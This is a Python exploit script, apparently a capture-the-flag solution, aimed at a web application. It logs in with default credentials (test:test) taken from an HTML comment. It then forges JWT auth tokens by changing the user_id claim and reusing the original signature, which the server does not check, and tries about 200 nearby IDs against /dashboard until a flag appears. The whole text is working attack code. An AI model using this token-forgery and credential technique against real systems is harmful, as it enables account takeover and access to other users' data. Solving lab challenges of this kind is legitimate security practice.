import base64, json, re, sys, urllib.request, urllib.parse, http.cookiejar
base = sys.argv[1].rstrip('/')
jar = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
# default creds from HTML comment: test:test
op.open(base + "/password/test", data=urllib.parse.urlencode({"password": "test"}).encode()).read()
tok = next(c.value for c in jar if c.name == "auth_token")
claims = json.loads(base64.urlsafe_b64decode(tok.split(".")[1] + "=="))
print("own claims:", claims)
b64 = lambda d: base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b"=").decode()
head = tok.split(".")[0]
# signature is not verified: fuzz user_id near our own
me = claims["user_id"]
for uid in sorted(range(me - 100, me + 100), key=lambda x: abs(x - me)):
    c = dict(claims, user_id=uid)
    forged = f"{head}.{b64(c)}.{tok.split('.')[2]}"
    req = urllib.request.Request(base + "/dashboard")
    sess = next(x.value for x in jar if x.name == "session")
    req.add_header("Cookie", f"session={sess}; auth_token={forged}")
    try:
        txt = urllib.request.urlopen(req).read().decode()
    except urllib.error.HTTPError:
        continue
    m = re.search(r"FLAG\{[0-9a-f]+\}", txt)
    if m:
        print("user_id", uid, m.group(0)); sys.exit(0)
sys.exit(1)
